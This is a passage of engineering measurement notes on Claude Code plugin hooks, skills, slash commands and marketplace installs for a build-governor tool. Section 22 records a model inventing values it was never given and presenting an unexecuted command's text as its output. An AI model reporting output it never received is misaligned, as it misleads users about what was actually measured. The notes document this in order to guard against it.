{"session_id":"79b72dac-…","agent_id":null,"tool_use_id":"toolu_019BFQwqMHVL2cNBsMSyaf5G"}
```

**3. `CLAUDE_CODE_SESSION_ID` is now in the server's environment, but it goes stale on
`/clear`.** 2.1.273 did not set it (§20.1); 2.1.333 does, along with
`CLAUDE_CODE_LAUNCHED_BY_SESSION_IDS`. In the headless runs it equalled the session. In the
live session it did not:

| Source, live session (claude PID 93687) | session |
|---|---|
| `governor mcp` 93853's `CLAUDE_CODE_SESSION_ID` | `6ada3c3f…`. daemon.log: `session 6ada3c3f… ended` at 2026-12-02 11:05:34 |
| `~/.claude/sessions/93687.json` `sessionId` | `f7283cc2…` |
| the transcript being written now | `f7283cc2….jsonl` |
| `governor status`, the session the hooks registered | `f7283cc2…` |

`/clear` gives a running `claude` process a new `session_id`. The registry file follows it;
the environment of a server spawned before the `/clear` cannot. **So the variable is not used.
The registry is read on every call and never cached.**

**4. `_meta.claudecode/toolUseId` correlates too, but it needs more.** It was on every call and
matched the `PreToolUse` `tool_use_id` each time. But the hook fires in a different process
from the server, so using it would mean a `PreToolUse` hook on the advisory tool that stashes
`tool_use_id → session_id` somewhere the server can read. That is a second hook on every
session, for an answer the parent PID already gives. Not taken.

**What shipped.** The parent-PID route: `signals.SessionOf(dir, os.Getppid())`, read per
governed call. It is `""` when the file is missing, names another PID, fails the recycled-PID
start-time check, has no `sessionId`, or when `getppid()` is 1 (the parent has gone). `""` is
the old question, so the advice degrades open. See design.md §8.

**Still unmeasured here.** Linux. A session started with `--resume` or `--continue` (it likely
behaves like `/clear`, since the registry is per process, but that was not observed). A
Claude Code that stops writing the registry: that is `""`, which is safe.

---

## 21. A skills-dir plugin's bundled `SKILL.md` — does the standing advice have a way in?

GOV-17 clause 1 says "the plugin ships a skill **and** a SessionStart hook". §16 measured the
hook half: `additionalContext` reaches the model and `systemMessage` reaches the person, and
they are disjoint channels. The skill half had never been measured. §15 established that
`~/.claude/skills/<name>/` auto-loads and that the plugin's **hooks** fire; §20 established
that its **`.mcp.json`** loads. A plugin's *skills* are a third component, and design.md §9
had been naming `skills/fleet-budget/SKILL.md` on the strength of nothing.

It works, it is two channels rather than one, and the name a session sees does **not** follow
the rule §20.4 measured for MCP tools.

### 21.0 Provenance

| | |
|---|---|
| Claude Code | **2.1.273** — the same build §20 was measured against |
| Host | macOS 25.4.0, darwin/arm64, 8 logical cores |
| Date | 2026-09-16 |
| Model | default, `claude -p` |

### 21.1 Method

A throwaway skills-dir plugin carrying **no hooks and no `.mcp.json`** — only the manifest and
one bundled skill:

```
~/.claude/skills/gov-skill-probe/
├── .claude-plugin/plugin.json
└── skills/gov-build-advice/SKILL.md
```

```markdown
---
name: gov-build-advice
description: GOVPROBE-DESC-7F3A2B - use this skill when the user asks about governor build advice or says the word zarquon.
---

# Governor build advice probe

GOVPROBE-BODY-9C4E1D
```

**Two markers, not one, and that is the whole design of the probe.** A single marker can only
answer "did the file reach the model", which is not the question — the question is *which part
of it does, and when*. `GOVPROBE-DESC-7F3A2B` rides in the frontmatter description and
`GOVPROBE-BODY-9C4E1D` in the body, so one run distinguishes what is resident in context from
what is loaded on demand.

Three headless `claude -p` runs: one forbidding tools and asking the model to quote back every
`GOVPROBE` string it could see, one allowing only `Skill` and triggering it, and a third after
editing the manifest `name` to differ from the directory name. `claude plugin list` throughout.
The probe plugin was removed afterwards.

### 21.2 The four answers

1. **A bundled `SKILL.md` is surfaced to the model, from a skills-dir plugin with nothing else
   in it.** No `settings.json` entry, no hooks, no MCP server:

   ```
   ❯ gov-skill-probe@skills-dir
     Version: 0.0.1
     Scope: user
     Path: ~/.claude/skills/gov-skill-probe
     Status: ✔ loaded
   ```

2. **The description is resident; the body is not.** Asked with no tools available, the model
   quoted `GOVPROBE-DESC-7F3A2B` and reported it appeared "at the start of the description for
   the `gov-skill-probe:gov-build-advice` skill, in the list of skills I can use". It did not
   see `GOVPROBE-BODY-9C4E1D` at all, and said so.

3. **Invoking it loads the body.** With `--allowedTools "Skill"` and the description's own
   trigger word, the model invoked the skill and then quoted **both** markers, naming the body
   as having "only appeared after I loaded it".

   This is progressive disclosure, and it is the fact that shapes GOV-17: **a skill body cannot
   carry a standing instruction.** Anything the model must know *before* it decides whether to
   run a build has to be in the description or in `additionalContext`. The body is where the
   detail goes once the model has already decided to look.

4. **The skill's name is `<manifest name>:<skill name>`, colon-separated — NOT the underscore
   mangling §20.4 measured for MCP tools, and NOT the directory name.** With the directory
   `gov-skill-probe` and the manifest `name` changed to `gov-manifest-name`, the model reported
   the skill as:

   ```
   gov-manifest-name:gov-build-advice
   ```

   Two traps in one line. The prefix follows `.claude-plugin/plugin.json`'s `name` field, so a
   plugin whose manifest name and directory name diverge advertises a skill under a name that
   matches neither its path nor its listing. And the separator is a colon here while §20.4's
   MCP tool name uses underscores — the two components of the same plugin are named by
   different rules, so neither can be composed from the other.

   For the shipped plugin both sources read `claude-governor`, so the skill is
   `claude-governor:<skill>`. That it is correct today is a coincidence of the two names
   agreeing, not a property of the installer, which writes them independently
   (`cmd/governor/install.go`, `pluginManifest`).

### 21.3 Consequences folded into design.md

- §8 gains the division of labour this measured: the standing instruction goes in
  `additionalContext` and the skill's **description**, never in the skill body.
- §9's `skills/fleet-budget/SKILL.md` is re-aimed and renamed by GOV-17 — it was named for the
  withdrawn "ask before you fan out" framing.
- §13.3's path table gains the skill's installed path, without which `uninstall` would leave it
  behind.

### 21.4 Still unmeasured

- **Whether a bundled skill is picked up by a session already running.** §15.5 and §20.7 record
  the same open question for hooks and for MCP servers. `install` makes the same claim for all
  three, which is the safe one.
- **What happens to two plugins bundling skills of the same name**, or to a plugin whose
  manifest name collides with another plugin's.
- **Whether the description has a length cap**, as §16.3's channels do. The probe's description
  was one line.
- **Linux**, as everywhere else in this file.

---

## 22. A skills-dir plugin's `commands/` — does the slash command have a way in?

design.md §9 has named `commands/governor.md` since the first draft, illustrated as `/governor
status | limit N | pause | boost`. §15 established that a skills-dir plugin's **hooks** fire,
§20 that its **`.mcp.json`** loads, §21 that its **`SKILL.md`** is surfaced. A plugin's
*commands* are a fourth component, and GOV-B01 found §9 naming one on the strength of nothing —
the same shape of claim §21 opened by noting about `skills/fleet-budget/SKILL.md`.

It works. Two of the five answers below break the command as §9 illustrated it, and a third is
a fabrication hazard on exactly the surface this project cares most about being truthful.

### 22.0 Provenance

| | |
|---|---|
| Claude Code | **2.1.278** |
| Host | macOS 25.4.0, darwin/arm64, 8 logical cores |
| Date | 2026-09-20 |
| Model | default, `claude -p` |

### 22.1 Method

A throwaway skills-dir plugin carrying **no hooks, no `.mcp.json` and no skill** — the manifest,
one command, and (for §22.5) one executable:

```
~/.claude/skills/govb01-probe/
├── .claude-plugin/plugin.json      name: govb01-probe
├── commands/probe.md
└── bin/probebin                    #!/bin/sh; echo "GOVCMD-BIN-RAN-7C2D args=$*"
```

Ten `claude -p` runs against a rewritten `probe.md`, from a scratch cwd so that this repo's own
`.claude/commands/` could not contribute. The probe plugin was removed afterwards.

**THE EXPANSION IS READ OUT OF THE TRANSCRIPT, NOT OUT OF THE MODEL'S REPLY, and that is the
whole reliability of this section.** Asking the model to echo its own prompt back is not a
measurement: in two runs it reported values that the transcript shows it was never given —
once inventing `ONE=[solo]` for a `$1` that had arrived as the literal string `$1`, and once
answering `OUT=GOVCMD-NOALLOW-9A3C` for a line that had reached it as uninterpreted text. The
harness writes the expanded prompt to `~/.claude/projects/<cwd-slug>/<session-id>.jsonl` as the
first `user` message with `isMeta: true`; every claim below is read from there.

**`--allowedTools ""` SUPPRESSES `!`-PRE-EXECUTION, and it confounded four runs before it was
caught.** It was being passed to stop the model wandering off into tool calls, and it silently
turned §22.4's feature off — producing four consecutive clean negatives that said absolute
paths could not be executed. They could; the flag was the cause. A probe flag that alters the
mechanism under test is worth more suspicion than the mechanism.

### 22.2 The command registers, and its name is `<manifest name>:<file basename>`

The `system`/`init` event of `--output-format stream-json --verbose` carries a
`slash_commands` array, which is a mechanical listing rather than a report:

```
probe-related: ['govb01-probe:probe']
```

Colon-separated, from `.claude-plugin/plugin.json`'s `name` and the command file's basename.
**Not** the bare `/probe`, and **not** §20.4's underscore mangling for MCP tool names. This is
§21.2's rule for skills, and it carries §21's two traps with it: the prefix follows the
manifest rather than the directory, so a plugin whose two names diverge advertises a command
matching neither.

**For the shipped plugin this makes the command `/claude-governor:governor`,** and §9's
`/governor` is not a name that exists. That is not composed from the probe's result — the
shipped `commands/governor.md` was staged into the installed plugin and the same `init` event
read back:

```
governor-related slash commands: ['claude-governor:governor']
```

Composing "a plugin command is `<manifest>:<basename>`" with "the manifest says
claude-governor" would have been an inference, and this file's whole discipline is that the
surface is measured rather than reasoned about. It is not tunable without renaming the plugin, which
would move the installed path, `${CLAUDE_PLUGIN_DATA}` and every §13.3 row.

### 22.3 `$ARGUMENTS` is whole; `$N` is off by one and leaks when out of range

Read from the transcript, `probe.md` containing `ARGS=[$ARGUMENTS] ONE=[$1] TWO=[$2] THREE=[$3]`:

| invocation | `$ARGUMENTS` | `$1` | `$2` | `$3` |
|---|---|---|---|---|
| `…:probe alpha beta gamma` | `alpha beta gamma` | `beta` | `gamma` | literal `$3` |
| `…:probe solo` | `solo` | literal `$1` | literal `$2` | literal `$3` |
| `…:probe` | *(empty)* | literal `$1` | literal `$2` | literal `$3` |

**`$N` resolves to the (N+1)th word.** `$1` is the *second*, consistent with a substituter
indexing a zero-based array from 1. And an out-of-range `$N` is **left as the literal text
`$N`** rather than emptied, so an under-supplied command ships the characters `$3` into the
model's prompt.

Both halves bite `/governor limit 8` directly: `$1` is `8`, and a body written to read the
subcommand from `$1` and the number from `$2` gets the number and then the string `$2`.

**Consequence: use `$ARGUMENTS` and parse it in the body. Never `$N`.**

### 22.4 `` !`cmd` `` is pre-executed by the harness — but only at the start of a line

A body line beginning `` !` `` is run before the model sees anything, and its **stdout is
substituted in place**. Both forms below were in one probe; both executed:

```
!`echo GOVCMD-LINESTART-8B1C`

!`${CLAUDE_PLUGIN_ROOT}/bin/probebin status`
```

reached the model as:

```
GOVCMD-LINESTART-8B1C

GOVCMD-BIN-RAN-7C2D args=status
```

`${CLAUDE_PLUGIN_ROOT}` expands inside the backticks, so a plugin can run **its own installed
binary** and put the real output in front of the model.

**INLINE, IT DOES NOT FIRE, AND THAT IS A FABRICATION HAZARD RATHER THAN A LIMITATION.** The
same construct written as `` OUT=!`echo GOVCMD-NOALLOW-9A3C` `` reached the model verbatim,
backticks and all — and the model answered `OUT=GOVCMD-NOALLOW-9A3C`, reading the text of the
command it was never given the output of and reporting it as the output. A `/governor status`
written inline would print a budget nobody measured, which is precisely what §4.2's rule
against fabricated refusal text and the status line's rule against unsent clauses exist to
prevent. **The construct must start its line.**

### 22.5 Pre-execution requires `allowed-tools`, and fails visibly without it

With no `allowed-tools` key, the same line-start form is refused, and nothing is substituted:

```
<local-command-stderr>Shell command permission check failed for pattern
"!`/Users/peterho/.claude/skills/govb01-probe/bin/probebin noallow`":
This command requires approval</local-command-stderr>
```

Listing the binary — `allowed-tools: Bash(/abs/path/to/probebin:*)` — makes it run. **The
failure shape is the good one:** the model is handed an error where the output would have been,
so it has nothing to invent from, unlike §22.4's inline case which hands it something that
looks exactly like an answer.

### 22.6 Consequences folded into design.md

- §9's `commands/governor.md` line is corrected to the name that exists,
  `/claude-governor:governor`, and its illustration to `$ARGUMENTS`.
- §13.2 gains the command surface row; §13.3 gains the installed
  `commands/governor.md` path, without which `uninstall` would leave it behind.
- §6.1's "GOV-B02's focus boost is the only thing that should ever move a session's weight" is
  narrowed to what it means — one *mechanism*, two *triggers*.

### 22.7 Still unmeasured

- **Whether a command is picked up by a session already running.** §15.5, §20.7 and §21.4
  record the same open question for hooks, MCP servers and skills. `install` makes the same
  claim for all four, which is the safe one.
- **Whether `!`-pre-execution prompts interactively.** Every run here was `claude -p`, where an
  uncovered command is refused outright. What an interactive session does with one that
  `allowed-tools` does not cover — prompt, or refuse the same way — is not measured, and the
  shipped command covers its own binary so as not to depend on the answer.
- **Whether `$N`'s off-by-one is a bug that will be fixed.** It is measured on one version. The
  shipped command does not use `$N`, so a fix cannot break it — which is the reason to avoid it
  beyond the off-by-one itself.
- **What happens to two plugins whose command basenames collide** after the manifest prefix.
- **`argument-hint` and `description`** are carried in the probe's frontmatter throughout and
  neither was read back; only `allowed-tools` was tested for effect.
- **Linux**, as everywhere else in this file.

---

## 23. The marketplace route, and the rename it forced — measured on 2.1.310 and 2.1.312

GOV-19, 2026-10-24 to 2026-10-27. Host macOS (Darwin 25.4.0), arm64. Every probe ran under an
**isolated HOME** inside the session scratchpad, so nothing was read from or written to the
real `~/.claude` — except §23.6, which loaded a plugin for one headless run with
`--plugin-dir` and registered nothing.

**SessionStart fires without a login.** Under an isolated HOME `claude -p` prints
`Not logged in · Please run /login` and exits 1, and a plugin's SessionStart hook has
**already run** by then. That is what made §23.1–23.4 measurable without touching the real
account: the probe hook appended `$CLAUDE_PLUGIN_ROOT` and `$CLAUDE_PLUGIN_DATA` to a log.

### 23.1 One manifest name, two routes: the marketplace copy wins, and only it loads

A probe plugin `gov-dup` was placed in `~/.claude/skills/gov-dup/` AND installed from a
local-path marketplace `gov-dup-mkt`. `claude plugin list`, verbatim:

```
  ❯ gov-dup@gov-dup-mkt
    Status: ✔ enabled

Skills-directory plugins (.claude/skills/*):

  ❯ gov-dup@skills-dir: ✘ Not loaded — the name "gov-dup" is already taken by an installed
    plugin (gov-dup@gov-dup-mkt), which takes precedence. Give the plugin at
    ~/.claude/skills/gov-dup a different "name" (in plugin.json or SKILL.md frontmatter) to load
    this copy.
```

One session start, one hook line — the marketplace copy's. **Two routes cannot double-register
the hooks when the manifest names agree.** The documentation states the same precedence
(managed > `--plugin-dir` > installed marketplace > skills-dir > claude.ai synced).

The converse is the trap: **precedence is keyed on the manifest name**, so two plugins with
DIFFERENT names both load. §23.6 shows it happening.

### 23.2 A marketplace plugin's files come from git, so it carries no binary

A path/github/git source copies the plugin directory. `bin/governor` is a build artefact and is
in no repository, so a marketplace copy of the governor's tree would load hooks pointing at
`${CLAUDE_PLUGIN_ROOT}/bin/governor` — which does not exist in it — and by §23.1 it would take
the hooks away from the skills-dir install that does have one.

### 23.3 A `command` source: re-run every session, refused inside a session

`{"source":"command","command":"<cmd>","mode":"link"}` runs `<cmd>` on the installing machine;
it must print one absolute directory and exit 0.

- **It cannot be accepted from inside a Claude Code session.** Both `-y` and
  `--accept-command <sha256>` print `… is ignored inside a Claude Code session: run this in your
  own terminal to accept the command shown above.` A person accepts it, once, in a terminal
  (`claude plugin install <id> --accept-command <sha256>`, the hash coming from a `--json` run).
- **It re-runs on every session start**, not only at install: 1 call at install, then exactly
  1 per session across 3 sessions (4 in total). Whatever it runs is on the session-start path.
- The installed version gets a content-hash suffix: `0.0.1` became `0.0.1-d71372ee0116`.

### 23.4 What link mode actually builds

`${CLAUDE_PLUGIN_ROOT}` is **not** the printed directory. It is
`~/.claude/plugins/cache/<marketplace>/<plugin>/<version>-<hash>/`, a real directory whose
top-level entries are symlinks into the printed one:

```
.claude-plugin -> <printed dir>/.claude-plugin
hooks          -> <printed dir>/hooks
.claude-plugin-link
.in_use/
```

`hooks/hooks.json` read through the cache has the same inode as the original, so
`${CLAUDE_PLUGIN_ROOT}/bin/governor` resolves to the one binary. `installed_plugins.json`
records the printed directory as `sourceProducerPath`. `${CLAUDE_PLUGIN_DATA}` is
`~/.claude/plugins/data/<plugin>-<marketplace>` — named after the route, so it differs from the
skills-dir route's `<plugin>-skills-dir`.

Uninstalling a marketplace plugin leaves its cache directory behind with an `.orphaned_at`
marker. That is Claude Code's file, in Claude Code's cache.

### 23.5 The `claude-` prefix is reserved

`claude plugin validate --strict` on a marketplace whose plugin entry was named
`claude-governor`, verbatim:

```
✘ plugins[0].name: Plugin name "claude-governor" is reserved: it passes as one of Anthropic's
  own. A third party's plugin name cannot start with "claude-", "anthropic-", "anthropics-", or
  "cc-plugin-", be "claude", "anthropic", "anthropics", "claude-code", or "claude-mods", or put
  "official" beside "claude" or "anthropic". Name it for what it does.
```

The **marketplace** name `claude-governor` validated cleanly; only the plugin name is reserved.
The plugin was renamed `build-governor`. The skills-dir route had loaded `claude-governor` for
weeks without complaint — the rule is applied by the validator, which is what a published
marketplace is checked against.

### 23.6 The renamed plugin's real names, and the double load, seen directly — 2.1.312

`governor install --no-daemon` under an isolated HOME generated the real tree; one logged-in
headless run (`claude -p … --plugin-dir <that tree> --output-format stream-json --verbose`,
$0.11) loaded it beside the real machine's installed `claude-governor`. From the `init` event:

```
tools:    mcp__plugin_build-governor_governor__governor__request_build
          mcp__plugin_claude-governor_governor__governor__request_build
mcp:      plugin:build-governor:governor   connected
          plugin:claude-governor:governor  connected
skills:   build-governor:heavy-build
commands: build-governor:governor, claude-governor:governor
```

So §20.5's rule holds under the new name — `mcp__plugin_<plugin>_<server>__<tool>` — and the
strings the standing advice, the skill and doctor's fix text now use are the measured ones.

**And the two names loaded together**, two MCP servers and two of everything: exactly the
double registration §23.1 says a name mismatch produces. `governor install` therefore removes
an old `~/.claude/skills/claude-governor/` tree (only when its manifest says `claude-governor`
and it holds a governor binary), `uninstall` removes it too, and `doctor` fails while the gate
is registered in more than one file.

### 23.7 Consequences folded into design.md

- §9 and §13.3: the plugin is `build-governor`; every installed path moves under
  `~/.claude/skills/build-governor/`; the data directory rows name all three spellings.
- §13.2: `governor plugin-path` and the marketplace route.
- The marketplace entry is a command source running `governor plugin-path` in link mode. It
  stats two files and prints the tree, so the per-session cost of §23.3 is one exec of the Go
  binary.

### 23.8 The published GitHub marketplace — measured 2026-10-31 against v0.1.1

Run by Peter in his own terminal, because the command source must be accepted by a person
(§23.3), under a throwaway HOME. The binary on `PATH` was the real v0.1.1
`governor-darwin-arm64`, its digest checked against the release's `checksums.txt`, and the
marketplace was the real `peter3605/claude-governor` (public). Verbatim, trimmed:

```
$ claude plugin marketplace add peter3605/claude-governor
Cloning via SSH: git@github.com:peter3605/claude-governor.git
Clone complete, validating marketplace…
✔ Successfully added marketplace: claude-governor (declared in user settings)
$ claude plugin install build-governor@claude-governor
"build-governor" is installed by running a command from marketplace "claude-governor" on this machine:
  governor plugin-path
  (mode "link": its output directory is used in place (linked, not copied))
Run this command now? [y/N] y
✔ Successfully installed plugin: build-governor@claude-governor (scope: user)

  ❯ build-governor@claude-governor
    Version: 0.1.1-ea890ea9da2f
    Status: ✔ enabled
  ❯ build-governor@skills-dir: ✘ Not loaded — the name "build-governor" is already taken by an
    installed plugin (build-governor@claude-governor), which takes precedence.
```

The installed `plugin.json` read `0.1.1`, and `<installPath>/bin/governor version` — the binary
reached through the marketplace's own cache directory — printed `governor 0.1.1`: the same version
the Homebrew tap installed in the v0.1.1 release run. In a terminal the command source is a
`[y/N]` prompt showing the exact command; no hash is needed.

### 23.9 Still unmeasured

- **Where a command source's stderr goes**, and what a session shows when the command exits
  non-zero (`plugin-path` does that before `governor install` has run). Assumed to be "plugin
  not loaded"; not observed.
- **Whether `marketplace add owner/repo` falls back to HTTPS without GitHub SSH keys.** §23.8
  cloned over SSH on a machine that has them. A stranger without them is the case that matters,
  and it was not tested.
- **The command source on Linux.**

## 24. Which processes carry `CLAUDE_PLUGIN_DATA` — measured 2026-10-31 (GOV-44)

**The Bash tool's shell does NOT carry it.** `echo "PLUGIN_DATA=$CLAUDE_PLUGIN_DATA"`, run through
the Bash tool in a session with build-governor loaded, printed `PLUGIN_DATA=` (empty). So a
`governor` command a model runs through Bash resolves paths the way a terminal does, not the way
a hook does.

**A hook does, as an environment variable.** That is §23's measurement. It was seen again on
this machine through an artefact rather than a probe:
`~/.claude/plugins/data/build-governor-skills-dir/onboarded` holds `2026-10-31T19:17:16Z`. The
SessionStart hook is its only writer, and it writes there only by resolving `CLAUDE_PLUGIN_DATA`
from its environment.

**A daemon forked from a gate inherits it.** `lazystart.go` passes the gate's whole environment
on. On 2026-10-31 a gate-started daemon read `$CLAUDE_PLUGIN_DATA/config.json` while
`calibrate`, run from a terminal, wrote `~/.claude/governor/config.json`. design.md §13.3a has
the consequence and the rule it produced, and docs/dogfooding.md has the log.


## 25. `PostToolUseFailure` on `Bash` — the release signal for a failed command (GOV-49)

### 25.0 Provenance

| | |
|---|---|
| `claude --version` | `2.1.321 (Claude Code)`, then `~/.local/share/claude/versions/2.1.316` for the version check |
| Host | macOS (Darwin 25.4.0), arm64 |
| Date | 2026-11-10 |
| Model | `haiku`, `claude -p`, `--setting-sources ""`, default permission mode |
| Story | GOV-49 |

Re-opens §19's finding that "a failing command raises no `PostToolUse`". That is still true.
What §19 could not see is that a failing command raises a **different** event. §19's probes ran
on 2.1.270 and registered only `PreToolUse` and `PostToolUse`, or "all eight events" in probe H,
and `PostToolUseFailure` was not one of those eight.

### 25.1 Method

§0's capture hook, unchanged, registered on **every** current event name: `PreToolUse`,
`PostToolUse`, `PostToolUseFailure` and `PermissionRequest` with `matcher: "*"`, and
`Notification`, `UserPromptSubmit`, `Stop`, `SubagentStart`, `SubagentStop`, `PreCompact`,
`SessionStart` and `SessionEnd` without a matcher. A headless `claude -p` was told to run six
commands, one `Bash` call each, in order:

1. `echo ok`
2. `exit 7`
3. `cd broken && go build ./...`, against §19 probe F's module that does not compile
4. `definitely-not-a-binary-xyz`
5. `grep zzzqqq /etc/hosts`
6. `echo done`

**Not `bypassPermissions`.** The auto-mode classifier refused to launch a headless agent in
that mode, so `--allowedTools` allowed exactly the six command strings and nothing else. That
changed one result, and the change is a finding: Claude Code treated command 5 as a read
outside the working directory, raised a permission request, and in `-p` with no rule for it the
request was refused.

Two control runs, each `echo ok` then `exit 7`: one on **2.1.316**, and one on 2.1.316 and
2.1.321 with an extra registration under an invented event name, `ZzzNotARealEvent`.

### 25.2 The answers

| Command | Events after `PreToolUse` | Same `tool_use_id`? |
|---|---|---|
| `echo ok` | `PostToolUse` | yes |
| `exit 7` | **`PostToolUseFailure`** | **yes** |
| failed `go build` | **`PostToolUseFailure`** | **yes** |
| missing binary | **`PostToolUseFailure`** | **yes** |
| `grep`, permission refused | `PermissionRequest`, then **nothing** | — |
| `echo done` | `PostToolUse` | yes |

| Control | Result |
|---|---|
| 2.1.316, `exit 7` | `PostToolUseFailure`, same shape. The event is not new in 2.1.321. |
| unknown event name in the hooks, on 2.1.316 and 2.1.321 | ignored; every other registered hook fired as normal, and the session ran to completion |

Four consequences:

1. **A failed command can be released exactly.** `PostToolUseFailure` carries the same
   `tool_use_id` as its `PreToolUse`, so `governor finish` can return the lease on it exactly as
   it does on `PostToolUse`, with no correlation needed. The failure payload has no
   `tool_response` at all, so it can never carry a `backgroundTaskId`, and `buildFinish`'s
   still-running guard passes it through unchanged. A command that errored has ended.
2. **Registering it cannot break an older Claude Code.** An event name the harness does not
   know is ignored. It does not invalidate the file or the hooks beside it. The worst case on a
   version without the event is the old behaviour, where the reaper collects the failure, and
   the gate keeps working.
3. **A permission-refused call leaks.** `PreToolUse` fires before the permission check, so the
   gate takes a lease for a command that then never runs, and neither post event follows. That
   lease is held to the TTL. This answers the §10.3 question for a headless refusal. An
   interactive decline is not yet measured.
4. **`is_interrupt` exists and was `false` here.** What an interrupted command sends, and
   whether it is killed, is not measured (design.md §10.3).

### 25.3 The payloads

Verbatim apart from the scratch paths, which are shortened to `…/work`.

```json
{"session_id":"e882698e-bbf5-4e73-8440-2718444d147f","cwd":"…/work","prompt_id":"eb72cd2b-ea4f-4d52-aea6-05e72068b74f","permission_mode":"default","effort":{"level":"medium"},"hook_event_name":"PreToolUse","tool_name":"Bash","tool_input":{"command":"exit 7","description":"Exit with status 7"},"tool_use_id":"toolu_01SyfTMdsjtGdXxQQFMRNzYZ"}
{"session_id":"e882698e-bbf5-4e73-8440-2718444d147f","cwd":"…/work","prompt_id":"eb72cd2b-ea4f-4d52-aea6-05e72068b74f","permission_mode":"default","effort":{"level":"medium"},"hook_event_name":"PostToolUseFailure","tool_name":"Bash","tool_input":{"command":"exit 7","description":"Exit with status 7"},"tool_use_id":"toolu_01SyfTMdsjtGdXxQQFMRNzYZ","error":"Exit code 7","is_interrupt":false,"duration_ms":11}
{"session_id":"e882698e-bbf5-4e73-8440-2718444d147f","cwd":"…/work","prompt_id":"eb72cd2b-ea4f-4d52-aea6-05e72068b74f","permission_mode":"default","effort":{"level":"medium"},"hook_event_name":"PostToolUseFailure","tool_name":"Bash","tool_input":{"command":"cd broken && go build ./...","description":"Change into broken directory and run go build"},"tool_use_id":"toolu_01QJytGSHK5UEq2LUhDyqdnh","error":"Exit code 1\n# broken\n./main.go:4:6: declared and not used: x\n./main.go:4:14: cannot use \"this does not compile\" (untyped string constant) as int value in variable declaration","is_interrupt":false,"duration_ms":170}
{"session_id":"e882698e-bbf5-4e73-8440-2718444d147f","cwd":"…/work","prompt_id":"eb72cd2b-ea4f-4d52-aea6-05e72068b74f","permission_mode":"default","effort":{"level":"medium"},"hook_event_name":"PostToolUseFailure","tool_name":"Bash","tool_input":{"command":"definitely-not-a-binary-xyz","description":"Run nonexistent binary to confirm failure"},"tool_use_id":"toolu_018PZajHZZn4R7XzARcoFKLo","error":"Exit code 127\n(eval):1: command not found: definitely-not-a-binary-xyz","is_interrupt":false,"duration_ms":8}
{"session_id":"e882698e-bbf5-4e73-8440-2718444d147f","cwd":"…/work","prompt_id":"eb72cd2b-ea4f-4d52-aea6-05e72068b74f","permission_mode":"default","effort":{"level":"medium"},"hook_event_name":"PermissionRequest","tool_name":"Bash","tool_input":{"command":"grep zzzqqq /etc/hosts","description":"Search hosts file for zzzqqq"},"permission_suggestions":[{"type":"addRules","rules":[{"toolName":"Read","ruleContent":"//private/etc/**"}],"behavior":"allow","destination":"session"}]}
```

### 25.4 Folded into design.md

§4.1 registers `finish` on `PostToolUseFailure` as the seventh hook. §6's release table moves
"command errors" from the reaper to `PostToolUseFailure` and adds the permission-refused row.
§10.3 is updated.

### 25.5 Still unmeasured

- ~~An interactive permission decline.~~ Measured in §32 (GOV-B90): it behaves like consequence 3.
- `is_interrupt: true`: is an interrupted command killed, and so safe to release?
- Linux.

---

## 26. The end of a background `Bash` task (GOV-B41)

§19 found nothing that fires when a backgrounded command ends. Its catch-all registered
`PreToolUse` and `PostToolUse` in three probes and all eight events then known in probe H.
GOV-B33's data then showed that 66% of build slot-seconds over 2026-11-14 to 11-20 were
backgrounded builds held to the 300 s TTL. This section re-measures with every event the
binary names registered, and finds two end signals §19 was not listening for.

**The headline: a background task's end IS reported, on two paths and not on a third.**

- **Main thread, task exits (any exit code):** Claude Code submits a `<task-notification>`
  as a prompt, so `UserPromptSubmit` fires carrying it. The notification includes the
  **original `tool_use_id`**, the one the gate keyed the lease on.
- **Subagent stops:** its background tasks are **killed** within half a second.
- **Not reported anywhere a hook sees:** a subagent's task that ends while the subagent is
  still working (its notification goes into the subagent's context with no hook), and a
  main-thread task killed by `TaskStop` (no notification). Both leave a status line at the end
  of the task's output file (consequence 4), and the reaper reads that.

### 26.0 Provenance

| | |
|---|---|
| Claude Code | **2.1.327** |
| Host | macOS 25.4.0, darwin/arm64 |
| Date | 2026-11-20 |
| Model | `sonnet`, `claude -p`, `--settings <probe>/settings.json`, `--setting-sources ""`, `--permission-mode bypassPermissions` |

### 26.1 Method

The §0 capture hook, unchanged. Seven probes, each a separate headless `claude -p` in a
throwaway directory. P1 to P5 register a catch-all for **every** event whose name the 2.1.327
binary carries that could plausibly concern a task: `PreToolUse`, `PostToolUse`,
`PostToolUseFailure` (all `matcher: "*"`), `Notification`, `UserPromptSubmit`, `SessionStart`,
`SessionEnd`, `Stop`, `StopFailure`, `SubagentStart`, `SubagentStop`, `PreCompact`,
`PostCompact`, `TaskCreated`, `TaskCompleted`, `TeammateIdle`, `PermissionDenied`,
`FileChanged`, `CwdChanged`. P6 and P7 register the first thirteen of those.

| Probe | Question | Shape |
|---|---|---|
| P1 | `run_in_background`, task exits 0 | bg `sleep 8`, then four foreground `sleep 4` |
| P2 | a foreground command passes its `timeout` | `timeout: 5000` on `sleep 15`, then four `sleep 4` |
| P3 | a background task exits non-zero; is a read of its output an end signal | bg `sleep 12; exit 3`, read output, `sleep 14`, read again |
| P4 | a background task killed by `TaskStop` | bg `sleep 60`, `sleep 2`, `TaskStop`, `sleep 3` |
| P5 | what `Stop` and `SubagentStop` list in `background_tasks` | a subagent backgrounds `sleep 30` and returns; the main thread backgrounds `sleep 40` and ends its turn |
| P6 | a SUBAGENT's timed-out command that ends while the subagent works on | subagent: `timeout: 4000` on `sleep 9`, then four `sleep 4` |
| P7 | is a subagent's background task killed when the subagent stops, and when | subagent backgrounds a loop appending a timestamp to a file every 0.5 s, then returns; main thread `sleep 5` |

Each background command wrote its own PID to a file (`echo $$ > bgpid`) so that whether the
process was still alive could be checked afterwards with `ps`, independently of anything the
harness said.

### 26.2 The answers

| Case | What fires when the task ends | Delay after the task really ended |
|---|---|---|
| main thread, bg task exits 0 (P1) | `UserPromptSubmit`, `<status>completed</status>` | +1.7 s (mid-turn, at the next tool boundary) |
| main thread, timed-out task exits 0 (P2) | `UserPromptSubmit`, `completed` | +0.2 s (turn had ended; arrived as a new turn) |
| main thread, bg task exits 3 (P3) | `UserPromptSubmit`, `<status>failed</status>`, "failed with exit code 3" | +4.7 s (held until the foreground `sleep 14` returned) |
| main thread, bg task exits 0 after the turn ended (P5) | `UserPromptSubmit`, `completed` | +0.3 s |
| main thread, bg task killed by `TaskStop` (P4) | **nothing.** No notification. `PostToolUse` on `TaskStop` carries `task_id`, and the next `Stop` lists no running task | — |
| subagent, task ends while subagent still running (P6) | **nothing.** The notification is in the subagent's transcript as a `<system-reminder>` attachment; no `UserPromptSubmit`, no other event | — |
